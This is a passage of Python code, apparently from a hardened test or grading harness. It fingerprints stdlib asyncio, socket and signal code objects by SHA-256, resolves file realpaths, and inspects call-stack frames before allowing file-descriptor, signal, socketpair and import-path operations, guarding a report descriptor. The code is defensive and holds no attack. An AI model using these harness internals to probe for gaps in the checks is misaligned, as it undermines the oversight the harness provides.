                        if _type(_sp_fn) is not _FunctionType:
                            return
                        if _type(_af_c) is not _EnumType or _type(_sk_c) is not _EnumType:
                            return
                        _af_int = False
                        for _mb in _type_mro_get(_af_c):
                            if _mb is _int:
                                _af_int = True
                                break
                        _sk_int = False
                        for _mb in _type_mro_get(_sk_c):
                            if _mb is _int:
                                _sk_int = True
                                break
                        if not (_af_int and _sk_int):
                            return
                        _fn_checks = ((_sp_fn, _STDLIB_SOCKET_REAL, _FP_SOCKET_SOCKETPAIR, None, True),)
                    elif _reg_name == "asyncio.runners":
                        if _priv_slot._runner_cls is not None or _mfile_real != _STDLIB_ASYNCIO_RUNNERS_REAL:
                            return
                        _rcls = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str and _k == "Runner":
                                _rcls = _v
                                break
                        if _type(_rcls) is not _type:
                            return
                        _rbases = _type_bases_get(_rcls)
                        if _type(_rbases) is not _tuple or _len(_rbases) != 1 or _rbases[0] is not _object:
                            return
                        _run_fn = _on_sig_fn = _rdd = None
                        for _k, _v in _mp_items(_type_dict_get(_rcls)):
                            if _type(_k) is _str:
                                if _k == "run":
                                    _run_fn = _v
                                elif _k == "_on_sigint":
                                    _on_sig_fn = _v
                                elif _k == "__dict__":
                                    _rdd = _v
                        if (
                            (_rdd is not None and _type(_rdd) is not _GetSetDescriptorType)
                            or _type(_run_fn) is not _FunctionType
                            or _type(_on_sig_fn) is not _FunctionType
                        ):
                            return
                        _fn_checks = (
                            (_run_fn, _STDLIB_ASYNCIO_RUNNERS_REAL, _FP_RUNNER_RUN, None, True),
                            (_on_sig_fn, _STDLIB_ASYNCIO_RUNNERS_REAL, _FP_RUNNER_ON_SIGINT, None, True),
                        )
                    elif _reg_name == "asyncio.events":
                        if _priv_slot._abs_ev_cls is not None or _mfile_real != _STDLIB_ASYNCIO_EVENTS_REAL:
                            return
                        _aecls = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str and _k == "AbstractEventLoop":
                                _aecls = _v
                                break
                        if _type(_aecls) is not _type:
                            return
                        _aebases = _type_bases_get(_aecls)
                        if _type(_aebases) is not _tuple or _len(_aebases) != 1 or _aebases[0] is not _object:
                            return
                        _aedd = None
                        for _k, _v in _mp_items(_type_dict_get(_aecls)):
                            if _type(_k) is _str and _k == "__dict__":
                                _aedd = _v
                                break
                        if _type(_aedd) is not _GetSetDescriptorType:
                            return
                    elif _reg_name == "asyncio.base_events":
                        if (
                            _priv_slot._base_ev_cls is not None
                            or _priv_slot._abs_ev_cls is None
                            or _mfile_real != _STDLIB_ASYNCIO_BASE_EVENTS_REAL
                        ):
                            return
                        _becls = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str and _k == "BaseEventLoop":
                                _becls = _v
                                break
                        if _type(_becls) is not _type:
                            return
                        _bebases = _type_bases_get(_becls)
                        if _type(_bebases) is not _tuple or _len(_bebases) != 1 or _bebases[0] is not _priv_slot._abs_ev_cls:
                            return
                        _bev_init = None
                        _has_dd = False
                        for _k, _v in _mp_items(_type_dict_get(_becls)):
                            if _type(_k) is _str:
                                if _k == "__init__":
                                    _bev_init = _v
                                elif _k == "__dict__":
                                    _has_dd = True
                        if _has_dd or _type(_bev_init) is not _FunctionType:
                            return
                        _desc = None
                        for _mb in _type_mro_get(_becls):
                            if _type(_mb) is not _type:
                                return
                            for _k, _v in _mp_items(_type_dict_get(_mb)):
                                if _type(_k) is _str and _k == "__dict__":
                                    if _type(_v) is not _GetSetDescriptorType:
                                        return
                                    if _desc is None:
                                        _desc = _v
                        if _desc is None:
                            return
                        _fn_checks = (
                            (_bev_init, _STDLIB_ASYNCIO_BASE_EVENTS_REAL, _FP_BASE_EV_INIT, None, True),
                        )
                    elif _reg_name == "asyncio.selector_events":
                        if (
                            _priv_slot._base_sel_cls is not None
                            or _priv_slot._base_ev_cls is None
                            or _mfile_real != _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL
                        ):
                            return
                        _bcls = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str and _k == "BaseSelectorEventLoop":
                                _bcls = _v
                                break
                        if _type(_bcls) is not _type:
                            return
                        _bbases = _type_bases_get(_bcls)
                        if _type(_bbases) is not _tuple or _len(_bbases) != 1 or _bbases[0] is not _priv_slot._base_ev_cls:
                            return
                        _pipe_fn = _init_fn = None
                        _has_dd = False
                        for _k, _v in _mp_items(_type_dict_get(_bcls)):
                            if _type(_k) is _str:
                                if _k == "_make_self_pipe":
                                    _pipe_fn = _v
                                elif _k == "__init__":
                                    _init_fn = _v
                                elif _k == "__dict__":
                                    _has_dd = True
                        if _has_dd or _type(_pipe_fn) is not _FunctionType or _type(_init_fn) is not _FunctionType:
                            return
                        _desc = None
                        for _mb in _type_mro_get(_bcls):
                            if _type(_mb) is not _type:
                                return
                            for _k, _v in _mp_items(_type_dict_get(_mb)):
                                if _type(_k) is _str and _k == "__dict__":
                                    if _type(_v) is not _GetSetDescriptorType:
                                        return
                                    if _desc is None:
                                        _desc = _v
                        if _desc is None:
                            return
                        _fn_checks = (
                            (_pipe_fn, _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL, _FP_BASE_SEL_PIPE, None, True),
                            (_init_fn, _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL, _FP_BASE_SEL_INIT, _bcls, True),
                        )
                    elif _reg_name == "asyncio.unix_events":
                        if (
                            _priv_slot._unix_sel_cls is not None
                            or _priv_slot._base_sel_cls is None
                            or _mfile_real != _STDLIB_ASYNCIO_UNIX_EVENTS_REAL
                        ):
                            return
                        _ucls = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str and _k == "_UnixSelectorEventLoop":
                                _ucls = _v
                                break
                        if _type(_ucls) is not _type:
                            return
                        _ubases = _type_bases_get(_ucls)
                        if _type(_ubases) is not _tuple or _len(_ubases) != 1 or _ubases[0] is not _priv_slot._base_sel_cls:
                            return
                        _u_init = None
                        _has_dd = False
                        for _k, _v in _mp_items(_type_dict_get(_ucls)):
                            if _type(_k) is _str:
                                if _k == "__init__":
                                    _u_init = _v
                                elif _k == "__dict__":
                                    _has_dd = True
                        if _has_dd or _type(_u_init) is not _FunctionType:
                            return
                        _desc = None
                        for _mb in _type_mro_get(_ucls):
                            if _type(_mb) is not _type:
                                return
                            for _k, _v in _mp_items(_type_dict_get(_mb)):
                                if _type(_k) is _str and _k == "__dict__":
                                    if _type(_v) is not _GetSetDescriptorType:
                                        return
                                    if _desc is None:
                                        _desc = _v
                        if _desc is None:
                            return
                        _fn_checks = ((_u_init, _STDLIB_ASYNCIO_UNIX_EVENTS_REAL, _FP_UNIX_SEL_INIT, _ucls, True),)
                    else:
                        return

                    # Pure-C inline verification of co_filename realpath, globals, exact closure, and
                    # structural SHA-256 fingerprint (zero FunctionType, zero mutable containers).
                    for _fn_obj, _exp_file_real, _exp_fp, _exp_cl_cls, _check_full in _fn_checks:
                        if _type(_fn_obj) is not _FunctionType:
                            return
                        _fn_code = _func_code_get(_fn_obj)
                        if _type(_fn_code) is not _CodeType:
                            return
                        _fn_file = _fn_code.co_filename
                        if _type(_fn_file) is not _str or not _fn_file:
                            return
                        _rp_p = _fn_file if _fn_file.startswith("/") else (_os_getcwd() + "/" + _fn_file)
                        _rp_q = _tuple(_rp_p.split("/"))
                        _rp_acc = ()
                        _rp_hops = 0
                        while _rp_q:
                            _rp_c = _rp_q[0]
                            _rp_q = _rp_q[1:]
                            if not _rp_c or _rp_c == ".":
                                continue
                            if _rp_c == "..":
                                if _rp_acc:
                                    _rp_acc = _rp_acc[:-1]
                                continue
                            _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                            try:
                                _rp_st = _os_lstat(_rp_cand)
                            except _OSError:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                _rp_hops += 1
                                if _rp_hops > 64:
                                    _rp_acc = _rp_acc + (_rp_c,)
                                    continue
                                try:
                                    _rp_lnk = _os_readlink(_rp_cand)
                                except _OSError:
                                    _rp_acc = _rp_acc + (_rp_c,)
                                    continue
                                if _rp_lnk.startswith("/"):
                                    _rp_acc = ()
                                _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                continue
                            _rp_acc = _rp_acc + (_rp_c,)
                        if ("/" + "/".join(_rp_acc)) != _exp_file_real:
                            return
                        if _check_full:
                            if _func_globals_get(_fn_obj) is not _md:
                                return
                            _cl = _func_closure_get(_fn_obj)
                            if _exp_cl_cls is None:
                                if _cl is not None:
                                    return
                            else:
                                if _type(_cl) is not _tuple or _len(_cl) != 1 or _type(_cl[0]) is not _CellType:
                                    return
                                try:
                                    _cc = _cell_contents_get(_cl[0])
                                except _ValueError:
                                    return
                                if _cc is not _exp_cl_cls:
                                    return
                            _h = _sha256()
                            _stk = ((0, _fn_code),)
                            while _stk:
                                _tag, _item = _stk[0]
                                _stk = _stk[1:]
                                if _tag == 2:
                                    _h.update(_item)
                                    continue
                                if _tag == 0:
                                    if _type(_item) is not _CodeType:
                                        return
                                    _qn = _item.co_qualname
                                    _nm = _item.co_name
                                    _cd = _item.co_code
                                    if _type(_qn) is not _str or _type(_nm) is not _str or _type(_cd) is not _bytes:
                                        return
                                    _qnb = _qn.encode("utf-8", "surrogatepass")
                                    _nmb = _nm.encode("utf-8", "surrogatepass")
                                    _h.update(b"C:" + _int_str(_len(_qnb)).encode("ascii") + b":" + _qnb + b";")
                                    _h.update(_int_str(_len(_nmb)).encode("ascii") + b":" + _nmb + b";")
                                    _h.update(_int_str(_len(_cd)).encode("ascii") + b":" + _cd + b";")
                                    for _tt, _tup in (
                                        (b"N", _item.co_names),
                                        (b"V", _item.co_varnames),
                                        (b"F", _item.co_freevars),
                                        (b"L", _item.co_cellvars),
                                    ):
                                        if _type(_tup) is not _tuple:
                                            return
                                        _h.update(_tt + _int_str(_len(_tup)).encode("ascii") + b"[")
                                        for _s in _tup:
                                            if _type(_s) is not _str:
                                                return
                                            _sb = _s.encode("utf-8", "surrogatepass")
                                            _h.update(_int_str(_len(_sb)).encode("ascii") + b":" + _sb + b",")
                                        _h.update(b"]")
                                    _h.update(
                                        b"A:"
                                        + _int_str(_item.co_argcount).encode("ascii") + b","
                                        + _int_str(_item.co_posonlyargcount).encode("ascii") + b","
                                        + _int_str(_item.co_kwonlyargcount).encode("ascii") + b","
                                        + _int_str(_item.co_flags).encode("ascii") + b";"
                                    )
                                    _consts = _item.co_consts
                                    if _type(_consts) is not _tuple:
                                        return
                                    _h.update(b"K" + _int_str(_len(_consts)).encode("ascii") + b"[")
                                    _sub = ()
                                    for _cv in _consts:
                                        _sub = _sub + ((1, _cv),)
                                    _stk = _sub + ((2, b"]E;"),) + _stk
                                else:
                                    _ct = _type(_item)
                                    if _item is None:
                                        _h.update(b"n;")
                                    elif _item is _Ellipsis:
                                        _h.update(b"e;")
                                    elif _ct is _bool:
                                        _h.update(b"b1;" if _item else b"b0;")
                                    elif _ct is _int:
                                        _h.update(b"i" + _int_str(_item).encode("ascii") + b";")
                                    elif _ct is _float:
                                        _h.update(b"d" + _float_hex(_item).encode("ascii") + b";")
                                    elif _ct is _complex:
                                        _h.update(b"j" + _float_hex(_item.real).encode("ascii") + b"," + _float_hex(_item.imag).encode("ascii") + b";")
                                    elif _ct is _bytes:
                                        _h.update(b"y" + _int_str(_len(_item)).encode("ascii") + b":" + _item + b";")
                                    elif _ct is _str:
                                        _sb = _item.encode("utf-8", "surrogatepass")
                                        _h.update(b"s" + _int_str(_len(_sb)).encode("ascii") + b":" + _sb + b";")
                                    elif _ct is _tuple:
                                        _h.update(b"t" + _int_str(_len(_item)).encode("ascii") + b"[")
                                        _sub = ()
                                        for _cv in _item:
                                            _sub = _sub + ((1, _cv),)
                                        _stk = _sub + ((2, b"]"),) + _stk
                                    elif _ct is _CodeType:
                                        _stk = ((0, _item),) + _stk
                                    else:
                                        return
                            if _h.digest() != _exp_fp:
                                return

                    if _reg_name == "socket":
                        _priv_slot._sock_mod = _mod
                        _priv_slot._sock_sp_code = _func_code_get(_sp_fn)
                        _priv_slot._af_cls = _af_c
                        _priv_slot._sk_cls = _sk_c
                    elif _reg_name == "asyncio.runners":
                        _priv_slot._runners_dict = _md
                        _priv_slot._runner_cls = _rcls
                        _priv_slot._runner_run_code = _func_code_get(_run_fn)
                        _priv_slot._runner_on_sigint_fn = _on_sig_fn
                    elif _reg_name == "asyncio.events":
                        _priv_slot._abs_ev_cls = _aecls
                    elif _reg_name == "asyncio.base_events":
                        _priv_slot._base_ev_cls = _becls
                    elif _reg_name == "asyncio.selector_events":
                        _priv_slot._sel_dict = _md
                        _priv_slot._base_sel_cls = _bcls
                        _priv_slot._sel_pipe_code = _func_code_get(_pipe_fn)
                        _priv_slot._sel_init_code = _func_code_get(_init_fn)
                        _priv_slot._sel_inst_dict_desc = _desc
                    elif _reg_name == "asyncio.unix_events":
                        _priv_slot._unix_sel_cls = _ucls
                        _priv_slot._unix_inst_dict_desc = _desc
                    return
                if event == "_harness.os.dup":
                    if _orig_os_dup is None or _len(args) != 2:
                        return
                    _fd, _out = args
                    if _type(_fd) is not _int or _fd == _report_fd or _type(_out) is not _list or _len(_out) != 0:
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _OS_DUP_STUB_ID:
                        return
                    try:
                        _out.append((True, _orig_os_dup(_fd)))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
                if event == "_harness.os.dup2":
                    if _orig_os_dup2 is None or _len(args) != 4:
                        return
                    _fd1, _fd2, _inh, _out = args
                    if (
                        _type(_fd1) is not _int
                        or _type(_fd2) is not _int
                        or (_type(_inh) is not _bool and _type(_inh) is not _int)
                        or _fd1 == _report_fd
                        or _fd2 == _report_fd
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _OS_DUP2_STUB_ID:
                        return
                    try:
                        _out.append((True, _orig_os_dup2(_fd1, _fd2, _bool(_inh))))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
                if event == "_harness.os.close":
                    if _orig_os_close is None or _len(args) != 2:
                        return
                    _fd, _out = args
                    if _type(_fd) is not _int or _fd == _report_fd or _type(_out) is not _list or _len(_out) != 0:
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _OS_CLOSE_STUB_ID:
                        return
                    try:
                        _out.append((True, _orig_os_close(_fd)))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
                if event == "_harness.os.closerange":
                    if _orig_os_closerange is None or _len(args) != 3:
                        return
                    _lo, _hi, _out = args
                    if (
                        _type(_lo) is not _int
                        or _type(_hi) is not _int
                        or (_lo <= _report_fd < _hi)
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _OS_CLOSERANGE_STUB_ID:
                        return
                    try:
                        _out.append((True, _orig_os_closerange(_lo, _hi)))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
                if event == "_harness.imp.fix_co_filename":
                    if _orig_fix_co_filename is None or _len(args) != 3:
                        return
                    _code, _path, _out = args
                    if (
                        _type(_code) is not _CodeType
                        or _type(_path) is not _str
                        or not _path
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _FIX_CO_STUB_ID:
                        return
                    _f = _f.f_back
                    if _f is None or _id(_f.f_code) != _COMPILE_BYTECODE_CODE_ID:
                        return
                    # Inlined import machinery + loader stack check (zero dict.get/mappingproxy.get).
                    _mp = _ph = _pic = None
                    for _k, _v in _dict_items(_mod_dict_get(_sys)):
                        if _type(_k) is _str:
                            if _k == "meta_path":
                                _mp = _v
                            elif _k == "path_hooks":
                                _ph = _v
                            elif _k == "path_importer_cache":
                                _pic = _v
                    if _type(_mp) is not _list or _id(_mp) != _ORIG_META_PATH_ID or _len(_mp) != _len(_ORIG_META_PATH_IDS):
                        return
                    for _i in _range(_len(_ORIG_META_PATH_IDS)):
                        if _id(_mp[_i]) != _ORIG_META_PATH_IDS[_i]:
                            return
                    if _id(_mp[0]) != _SEAL_FINDER_ID:
                        return
                    _seal_cls = _type(_mp[0])
                    if _id(_seal_cls) != _ORIG_SEAL_CLS_ID or _type(_seal_cls) is not _type:
                        return
                    _cur_sb = _type_bases_get(_seal_cls)
                    if _len(_cur_sb) != _len(_ORIG_SEAL_BASES):
                        return
                    for _bi in _range(_len(_ORIG_SEAL_BASES)):
                        if _cur_sb[_bi] is not _ORIG_SEAL_BASES[_bi]:
                            return
                    _cls_dict = _type_dict_get(_seal_cls)
                    if _len(_cls_dict) != _len(_ORIG_SEAL_CLS_DICT):
                        return
                    _matched = 0
                    for _k, _v in _mp_items(_cls_dict):
                        if _type(_k) is not _str:
                            return
                        _found = False
                        for _ck, _cid in _ORIG_SEAL_CLS_DICT:
                            if _k == _ck:
                                if _id(_v) != _cid:
                                    return
                                _found = True
                                _matched += 1
                                break
                        if not _found:
                            return
                    if _matched != _len(_ORIG_SEAL_CLS_DICT):
                        return
                    if _type(_ph) is not _list or _id(_ph) != _ORIG_PATH_HOOKS_ID or _len(_ph) != _len(_ORIG_PATH_HOOKS_IDS):
                        return
                    for _i in _range(_len(_ORIG_PATH_HOOKS_IDS)):
                        if _id(_ph[_i]) != _ORIG_PATH_HOOKS_IDS[_i]:
                            return
                    if _type(_pic) is not _dict or _id(_pic) != _ORIG_PATH_IMPORTER_CACHE_ID:
                        return
                    for _v in _dict_values(_pic):
                        if _v is None:
                            continue
                        if _type(_v) is not _FILE_FINDER_CLS:
                            return
                        _vd = _FF_DICT_GET(_v)
                        if _type(_vd) is not _dict:
                            return
                        _loaders = None
                        for _vk, _vv in _dict_items(_vd):
                            if _type(_vk) is not _str or _vk not in _ALLOWED_FF_KEYS:
                                return
                            if _vk == "_loaders":
                                _loaders = _vv
                        if _type(_loaders) is not _list:
                            return
                        for _pair in _loaders:
                            if _type(_pair) is not _tuple or _len(_pair) != 2 or _type(_pair[0]) is not _str:
                                return
                            _lcls = _pair[1]
                            _ok_l = False
                            for _al in _ALLOWED_FF_LOADERS:
                                if _lcls is _al:
                                    _ok_l = True
                                    break
                            if not _ok_l:
                                return
                    _imm = _f
                    while _imm is not None and _id(_imm.f_code) == _CALL_WITH_FRAMES_REMOVED_ID:
                        _imm = _imm.f_back
                    if _imm is None or _id(_imm.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS:
                        return
                    _imm_back = _imm.f_back
                    if _imm_back is None or (
                        _id(_imm_back.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS
                        and _id(_imm_back.f_code) not in _HARNESS_CODE_IDS
                    ):
                        return
                    _fie_io = None
                    for _k, _v in _dict_items(_mod_dict_get(_FIE_MOD)):
                        if _type(_k) is _str and _k == "_io":
                            _fie_io = _v
                            break
                    if _type(_fie_io) is not _ModuleType or _id(_fie_io) != _ORIG_FIE_IO_ID:
                        return
                    _fie_fileio = None
                    for _k, _v in _dict_items(_mod_dict_get(_fie_io)):
                        if _type(_k) is _str and _k == "FileIO":
                            _fie_fileio = _v
                            break
                    if _id(_fie_fileio) != _ORIG_FILEIO_ID:
                        return
                    for _lcls, _lbases, _litems in _PINNED_LOADER_SPECS:
                        _cb = _type_bases_get(_lcls)
                        if _len(_cb) != _len(_lbases):
                            return
                        for _bi in _range(_len(_lbases)):
                            if _cb[_bi] is not _lbases[_bi]:
                                return
                        _ld = _type_dict_get(_lcls)
                        if _len(_ld) != _len(_litems):
                            return
                        _lmatched = 0
                        for _k, _v in _mp_items(_ld):
                            if _type(_k) is not _str:
                                return
                            _lfound = False
                            for _lk, _lcid in _litems:
                                if _k == _lk:
                                    if _id(_v) != _lcid:
                                        return
                                    _lfound = True
                                    _lmatched += 1
                                    break
                            if not _lfound:
                                return
                        if _lmatched != _len(_litems):
                            return
                    # Realpath of _path (pure tuple)
                    _rp_p = _path if _path.startswith("/") else (_os_getcwd() + "/" + _path)
                    _rp_q = _tuple(_rp_p.split("/"))
                    _rp_acc = ()
                    _rp_hops = 0
                    while _rp_q:
                        _rp_c = _rp_q[0]
                        _rp_q = _rp_q[1:]
                        if not _rp_c or _rp_c == ".":
                            continue
                        if _rp_c == "..":
                            if _rp_acc:
                                _rp_acc = _rp_acc[:-1]
                            continue
                        _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                        try:
                            _rp_st = _os_lstat(_rp_cand)
                        except _OSError:
                            _rp_acc = _rp_acc + (_rp_c,)
                            continue
                        if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                            _rp_hops += 1
                            if _rp_hops > 64:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            try:
                                _rp_lnk = _os_readlink(_rp_cand)
                            except _OSError:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            if _rp_lnk.startswith("/"):
                                _rp_acc = ()
                            _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                            continue
                        _rp_acc = _rp_acc + (_rp_c,)
                    _exp_real = "/" + "/".join(_rp_acc)
                    _has_find_and_load = False
                    _saw_loader_match = False
                    _cur = _imm
                    while _cur is not None:
                        _fcid = _id(_cur.f_code)
                        if _fcid in _LOADER_METHOD_CODE_IDS:
                            _ldr = None
                            for _k, _v in _flp_items(_cur.f_locals):
                                if _type(_k) is _str and _k == "self":
                                    _ldr = _v
                                    break
                            if _ldr is None or _type(_ldr) is not _SOURCE_FILE_LOADER_CLS:
                                return
                            _ldr_dict = _SFL_DICT_GET(_ldr)
                            if _type(_ldr_dict) is not _dict:
                                return
                            _ldr_path = None
                            for _dk, _dv in _dict_items(_ldr_dict):
                                if _type(_dk) is not _str or (_dk != "name" and _dk != "path"):
                                    return
                                if _dk == "path":
                                    _ldr_path = _dv
                            if _type(_ldr_path) is not _str or not _ldr_path:
                                return
                            try:
                                _st = _os_stat(_ldr_path)
                            except _OSError:
                                return
                            if (_st.st_mode & _S_IFMT) != _S_IFREG:
                                return
                            _rp_p = _ldr_path if _ldr_path.startswith("/") else (_os_getcwd() + "/" + _ldr_path)
                            _rp_q = _tuple(_rp_p.split("/"))
                            _rp_acc = ()
                            _rp_hops = 0
                            while _rp_q:
                                _rp_c = _rp_q[0]
                                _rp_q = _rp_q[1:]
                                if not _rp_c or _rp_c == ".":
                                    continue
                                if _rp_c == "..":
                                    if _rp_acc:
                                        _rp_acc = _rp_acc[:-1]
                                    continue
                                _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                try:
                                    _rp_st = _os_lstat(_rp_cand)
                                except _OSError:
                                    _rp_acc = _rp_acc + (_rp_c,)
                                    continue
                                if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                    _rp_hops += 1
                                    if _rp_hops > 64:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    try:
                                        _rp_lnk = _os_readlink(_rp_cand)
                                    except _OSError:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    if _rp_lnk.startswith("/"):
                                        _rp_acc = ()
                                    _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                    continue
                                _rp_acc = _rp_acc + (_rp_c,)
                            _ldr_real = "/" + "/".join(_rp_acc)
                            if not _ldr_real.startswith(_ALLOWED_IMPORT_ROOT_PREFIXES):
                                return
                            if not _saw_loader_match:
                                if _ldr_real != _exp_real:
                                    return
                                _saw_loader_match = True
                        elif _fcid in _FROZEN_IMPORTER_CODE_IDS:
                            _fcls = None
                            for _k, _v in _flp_items(_cur.f_locals):
                                if _type(_k) is _str and _k == "cls":
                                    _fcls = _v
                                    break
                            if _fcls is not None and _fcls is not _FROZEN_IMPORTER_CLS:
                                return
                        if _fcid == _FIND_AND_LOAD_CODE_ID:
                            _has_find_and_load = True
                            break
                        _cur = _cur.f_back
                    if not (_has_find_and_load and _saw_loader_match):
                        return
                    try:
                        _out.append((True, _orig_fix_co_filename(_code, _path)))
                    except _BaseException as _exc:
                        _out.append((False, _exc))
                    return
                if event == "_harness.signal.call":
                    if (
                        _orig_signal is None
                        or _priv_slot._runner_cls is None
                        or _priv_slot._runners_dict is None
                        or _priv_slot._runner_run_code is None
                        or _priv_slot._runner_on_sigint_fn is None
                        or _len(args) != 3
                    ):
                        return
                    _sig_num, _handler, _out = args
                    if _type(_out) is not _list or _len(_out) != 0:
                        return
                    if (
                        _type(_sig_num) is not _int and _type(_sig_num) is not _Signals_cls
                    ) or _int_eq(_sig_num, _SIGINT_VAL) is not True:
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _SIGNAL_STUB_ID:
                        return
                    _f_sig = _f.f_back
                    if _f_sig is None or _type(_f_sig.f_code.co_name) is not _str or _f_sig.f_code.co_name != "signal":
                        return
                    _f_run = _f_sig.f_back
                    if (
                        _f_run is None
                        or _f_run.f_code is not _priv_slot._runner_run_code
                        or _f_run.f_globals is not _priv_slot._runners_dict
                    ):
                        return
                    _g_sig = None
                    for _k, _v in _dict_items(_priv_slot._runners_dict):
                        if _type(_k) is _str and _k == "signal":
                            _g_sig = _v
                            break
                    if _g_sig is not _signal_mod:
                        return
                    _self = None
                    for _k, _v in _flp_items(_f_run.f_locals):
                        if _type(_k) is _str and _k == "self":
                            _self = _v
                            break
                    if _self is None or _type(_self) is not _priv_slot._runner_cls:
                        return
                    _handler_ok = False
                    if _handler is _default_int_handler:
                        _handler_ok = True
                    elif _type(_handler) is _partial_cls:
                        _pfunc = _partial_func_get(_handler)
                        if (
                            _type(_pfunc) is _MethodType
                            and _method_self_get(_pfunc) is _self
                            and _method_func_get(_pfunc) is _priv_slot._runner_on_sigint_fn
                        ):
                            _handler_ok = True
                    if not _handler_ok:
                        return
                    _sig_fn = _f_sig.f_code.co_filename
                    if _type(_sig_fn) is not _str or not _sig_fn:
                        return
                    _rp_p = _sig_fn if _sig_fn.startswith("/") else (_os_getcwd() + "/" + _sig_fn)
                    _rp_q = _tuple(_rp_p.split("/"))
                    _rp_acc = ()
                    _rp_hops = 0
                    while _rp_q:
                        _rp_c = _rp_q[0]
                        _rp_q = _rp_q[1:]
                        if not _rp_c or _rp_c == ".":
                            continue
                        if _rp_c == "..":
                            if _rp_acc:
                                _rp_acc = _rp_acc[:-1]
                            continue
                        _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                        try:
                            _rp_st = _os_lstat(_rp_cand)
                        except _OSError:
                            _rp_acc = _rp_acc + (_rp_c,)
                            continue
                        if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                            _rp_hops += 1
                            if _rp_hops > 64:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            try:
                                _rp_lnk = _os_readlink(_rp_cand)
                            except _OSError:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            if _rp_lnk.startswith("/"):
                                _rp_acc = ()
                            _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                            continue
                        _rp_acc = _rp_acc + (_rp_c,)
                    if ("/" + "/".join(_rp_acc)) == _STDLIB_SIGNAL_REAL:
                        try:
                            _out.append((True, _orig_signal(_SIGINT_VAL, _handler)))
                        except _BaseException as _exc:
                            _out.append((False, _exc))
                    return
                if event == "_harness.socketpair.call":
                    _sp_fn = _priv_slot._fn
                    _af_unix = _priv_slot._af_unix
                    _sock_stream = _priv_slot._sock_stream
                    _sock_mod = _priv_slot._sock_mod
                    _sock_sp_code = _priv_slot._sock_sp_code
                    _af_cls = _priv_slot._af_cls
                    _sk_cls = _priv_slot._sk_cls
                    _sel_dict = _priv_slot._sel_dict
                    _base_sel_cls = _priv_slot._base_sel_cls
                    _sel_pipe_code = _priv_slot._sel_pipe_code
                    _sel_init_code = _priv_slot._sel_init_code
                    if (
                        _sp_fn is None
                        or _af_unix is None
                        or _sock_stream is None
                        or _sock_mod is None
                        or _sock_sp_code is None
                        or _sel_dict is None
                        or _base_sel_cls is None
                        or _len(args) != 3
                    ):
                        return
                    _ca, _ckw, _out = args
                    if (
                        _type(_ca) is not _tuple
                        or _len(_ca) != 3
                        or _type(_ckw) is not _dict
                        or _len(_ckw) != 0
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    _a0, _a1, _a2 = _ca
                    _a0_ok = (_type(_a0) is _int or (_af_cls is not None and _type(_a0) is _af_cls)) and (_int_eq(_a0, _af_unix) is True)
                    _a1_ok = (_type(_a1) is _int or (_sk_cls is not None and _type(_a1) is _sk_cls)) and (_int_eq(_a1, _sock_stream) is True)
                    _a2_ok = _type(_a2) is _int and (_int_eq(_a2, 0) is True)
                    if not (_a0_ok and _a1_ok and _a2_ok):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _SOCKETPAIR_STUB_ID:
                        return
                    _f_sp = _f.f_back
                    if _f_sp is None or _f_sp.f_code is not _sock_sp_code:
                        return
                    _f_pipe = _f_sp.f_back
                    if _f_pipe is None or _f_pipe.f_code is not _sel_pipe_code or _f_pipe.f_globals is not _sel_dict:
                        return
                    _f_init = _f_pipe.f_back
